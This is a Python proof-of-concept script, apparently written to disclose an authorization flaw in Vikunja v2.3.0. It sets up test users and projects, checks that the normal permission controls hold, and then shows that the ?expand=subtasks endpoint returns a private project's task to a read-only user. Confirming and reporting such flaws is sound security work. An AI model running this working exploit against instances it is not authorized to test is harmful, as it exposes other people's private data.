#!/usr/bin/env python3
"""Vikunja v2.3.0: cross-project task disclosure via ?expand=subtasks.

A user with read access to project P1 can read full task objects (title,
description, ...) from a project P2 they have no access to, if a P2 task is
linked as a subtask of a P1 task. The 2.2.1 fix "Filter related tasks by
project access" only filters related_tasks; the expand=subtasks query in
pkg/models/task_search.go fetches subtasks without any project-access filter.
"""
import json
import secrets
import sys
import urllib.error
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"


def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw


def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)


def must(status, body, ok, what):
    if status not in ok:
        fail(f"{what}: HTTP {status} {body}")
    return body


def user(name):
    pw = "Pw-" + secrets.token_hex(8)
    must(*req("POST", "/register", body={"username": name, "password": pw, "email": name + "@example.com"}), (200, 201), "register " + name)
    b = must(*req("POST", "/login", body={"username": name, "password": pw}), (200,), "login " + name)
    return b["token"]


def main():
    sfx = secrets.token_hex(4)
    owner = user("owner_" + sfx)
    reader_name = "reader_" + sfx
    reader = user(reader_name)

    p1 = must(*req("PUT", "/projects", owner, {"title": "P1 shared"}), (200, 201), "create P1")["id"]
    p2 = must(*req("PUT", "/projects", owner, {"title": "P2 private"}), (200, 201), "create P2")["id"]
    # reader gets READ-ONLY access to P1 only
    must(*req("PUT", f"/projects/{p1}/users", owner, {"username": reader_name, "permission": 0}), (200, 201), "share P1")

    secret = "SECRET-" + secrets.token_hex(8)
    ta = must(*req("PUT", f"/projects/{p1}/tasks", owner, {"title": "public parent"}), (200, 201), "task in P1")["id"]
    ts = must(*req("PUT", f"/projects/{p2}/tasks", owner, {"title": "private task", "description": secret}), (200, 201), "task in P2")["id"]
    must(*req("PUT", f"/tasks/{ta}/relations", owner, {"other_task_id": ts, "relation_kind": "subtask"}), (200, 201), "relation")

    # ---- Controls: the permission rule holds on the normal paths ----
    st, b = req("GET", f"/projects/{p2}", reader)
    if st != 403:
        fail(f"control: reader can read P2 directly (HTTP {st})")
    st, b = req("GET", f"/tasks/{ts}", reader)
    if st != 403:
        fail(f"control: reader can read P2 task directly (HTTP {st})")
    st, b = req("GET", f"/tasks/{ta}", reader)
    if st != 200:
        fail(f"control: reader cannot read P1 task (HTTP {st})")
    if secret in json.dumps(b):
        fail("control: related_tasks already leaks the P2 task (different bug)")
    st, b = req("GET", f"/projects/{p1}/tasks", reader)
    if st != 200 or any(t.get("id") == ts for t in b or []):
        fail(f"control: plain P1 task list unexpected (HTTP {st})")
    print(f"control OK: reader gets 403 on P2 (project {p2}) and its task {ts}; related_tasks of P1 task is filtered")

    # ---- Gap: expand=subtasks returns the inaccessible P2 task in full ----
    leaked = None
    for path in (f"/projects/{p1}/tasks?expand=subtasks", "/tasks?expand=subtasks"):
        st, b = req("GET", path, reader)
        if st == 200 and isinstance(b, list):
            for t in b:
                if t.get("id") == ts and t.get("description") == secret and t.get("project_id") == p2:
                    leaked = (path, t)
                    break
        if leaked:
            break
    if not leaked:
        fail("gap not reproduced: expand=subtasks did not return the P2 task")
    path, t = leaked
    print(f"GAP: GET {path} as read-only P1 user returned task {t['id']} from project {t['project_id']} "
          f"(no access) with title={t['title']!r} description={t['description']!r}")
    print("PROOF: OK")
    sys.exit(0)


if __name__ == "__main__":
    main()
